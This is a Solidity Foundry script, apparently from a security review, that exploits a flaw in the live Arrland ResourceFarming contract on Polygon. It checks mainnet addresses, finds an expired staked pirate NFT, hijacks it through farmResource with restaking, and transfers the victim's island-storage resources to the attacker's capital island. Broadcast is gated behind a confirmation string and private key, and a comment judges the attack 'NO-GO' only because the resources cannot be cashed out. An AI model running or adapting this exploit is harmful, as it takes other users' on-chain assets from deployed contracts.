// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IRegistry {
    function getContractAddress(bytes32 interfaceId) external view returns (address);
}

interface IERC721 {
    function ownerOf(uint256 tokenId) external view returns (address);
}

interface IResourceFarming {
    function farmingInfo(address _collectionAddress, uint256 tokenId) external view returns (
        address owner,
        address collectionAddress,
        uint256 storedTokenId,
        uint256 startTime,
        uint256 endTime,
        uint256 days_count,
        bool useRum,
        string memory resource,
        string memory resourceToBurn
    );
    function farmResource(
        address collectionAddress,
        uint256 tokenId,
        string memory resource,
        uint256 days_count,
        bool useRum,
        string memory resourceToBurn,
        bool isRestake
    ) external payable;
    function isPirateStakedByOwner(address collectionAddress, uint256 tokenId, address owner) external view returns (bool);
}

interface IStorageManagement {
    function getAssignedStorage(address collectionAddress, uint256 tokenId) external view returns (address, uint256);
    function getTotalResourcesInStorage(address collectionAddress, uint256 tokenId) external view returns (uint256);
    function getAllResourceBalances(address collectionAddress, uint256 tokenId) external view returns (string[] memory, uint256[] memory);
}

interface IIslandManagement {
    function setCapitalIsland(uint256 islandId) external;
    function getCapitalIsland(address owner) external view returns (uint256);
    function transferResourceToCapital(
        address pirateCollectionContract,
        uint256 pirateTokenId,
        string memory resource,
        uint256 amount
    ) external;
}

interface IFeeManagement {
    function calculateMaticFee(uint256 days_count) external view returns (uint256);
}

/// @notice EX-303 Arrland ResourceFarming.farmResource(isRestake=true) hijack demonstration.
/// VERDICT NO-GO: the on-chain hijack is real, but stolen resources are internal accounting
/// balances with no live conversion/market/exit. Dry-run by default. Broadcast only with
/// CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX303_NO_GO, PRIVATE_KEY, ISLAND_ID (owned by sender).
contract ArrlandFarmResourceHijackDemo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = address(uint160(0x00000000000000000000636f6e736f6c652e6c6f67));

    address constant REG = address(uint160(0x00daf8728c9ed7cbccf8e24226b0794943e394f778));
    address constant RF = address(uint160(0x002b448c5218c3aabf8517b5b3de54b0e817231daf));
    address constant INH = address(uint160(0x00a1b3afc3e025c617bac5bf89ed259fdb789d506c));
    address constant ISL = address(uint160(0x00d861ae58f9f098ed0d6fe6347288ff26bda6aad1));
    address constant SM = address(uint160(0x009e01862a7ec1865e047834356b19d8e81111c45d));
    address constant ISLM = address(uint160(0x00a28f15cf6f9e616a8870563325a47765b92a0290));
    address constant FEE = address(uint160(0x0083823206c23b3570027050d5da8b18bd1f5c814c));
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX303_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 137, "ABORT: wrong chain id (want Polygon 137)");
        require(RF.code.length == 18416, "ABORT: ResourceFarming bytecode size changed");
        require(ISLM.code.length == 6663, "ABORT: IslandManagement bytecode size changed");
        require(INH.code.length == 12606, "ABORT: Inhabitants bytecode size changed");
        require(ISL.code.length == 12159, "ABORT: IslandNft bytecode size changed");
        require(IRegistry(REG).getContractAddress(keccak256("IResourceFarming")) == RF, "ABORT: registry RF changed");
        require(IRegistry(REG).getContractAddress(keccak256("IIslandManagement")) == ISLM, "ABORT: registry IslandManagement changed");
        require(IRegistry(REG).getContractAddress(keccak256("IStorageManagement")) == SM, "ABORT: registry StorageManagement changed");

        uint256 pirateId = vm.envOr("PIRATE_ID", uint256(487));
        (address oldOwner,, uint256 storedTid,, uint256 endTime,, ,, ) = IResourceFarming(RF).farmingInfo(INH, pirateId);
        require(storedTid == pirateId, "ABORT: pirate not staked in ResourceFarming");
        require(oldOwner != address(0), "ABORT: empty farming owner");
        require(endTime < block.timestamp, "ABORT: pirate farming period not expired");
        require(IERC721(INH).ownerOf(pirateId) == RF, "ABORT: pirate NFT not escrowed");
        (address storageCollection, uint256 storageTokenId) = IStorageManagement(SM).getAssignedStorage(INH, pirateId);
        require(storageCollection == ISL && storageTokenId != 0, "ABORT: no island storage assigned");
        uint256 totalResources = IStorageManagement(SM).getTotalResourcesInStorage(INH, pirateId);
        require(totalResources > 0, "ABORT: victim island storage has zero resources");

        uint256 fee = IFeeManagement(FEE).calculateMaticFee(1);
        require(fee <= 0.1 ether, "ABORT: unexpected 1-day fee > 0.1 POL");

        (string[] memory names, uint256[] memory balances) = IStorageManagement(SM).getAllResourceBalances(INH, pirateId);
        uint256 nonZero;
        for (uint256 i = 0; i < balances.length; i++) if (balances[i] > 0) nonZero++;

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        uint256 islandId = vm.envOr("ISLAND_ID", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;

        if (!armed) {
            _log("DRY_RUN: preflight OK. Expired pirate is hijackable; island storage has resources.");
            _log("VERDICT NO-GO: resources are internal accounting with no live conversion/market/exit.");
            _log("Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX303_NO_GO, PRIVATE_KEY, ISLAND_ID (owned by sender) to broadcast.");
            return;
        }

        require(islandId != 0, "ABORT: set ISLAND_ID to an island NFT you own");
        address sender = vm.addr(pk);
        require(IERC721(ISL).ownerOf(islandId) == sender, "ABORT: sender does not own ISLAND_ID");
        require(nonZero > 0, "ABORT: no non-zero resource balances");

        vm.startBroadcast(pk);
        if (IIslandManagement(ISLM).getCapitalIsland(sender) != islandId) {
            IIslandManagement(ISLM).setCapitalIsland(islandId);
        }
        IResourceFarming(RF).farmResource{value: fee}(INH, pirateId, "cotton", 1, false, "", true);
        for (uint256 i = 0; i < names.length; i++) {
            if (balances[i] == 0) continue;
            IIslandManagement(ISLM).transferResourceToCapital(INH, pirateId, names[i], balances[i]);
        }
        vm.stopBroadcast();
        _log("BROADCASTED NO-GO demo: hijack + resource transfer to capital island; no verified cash exit exists.");
    }
}
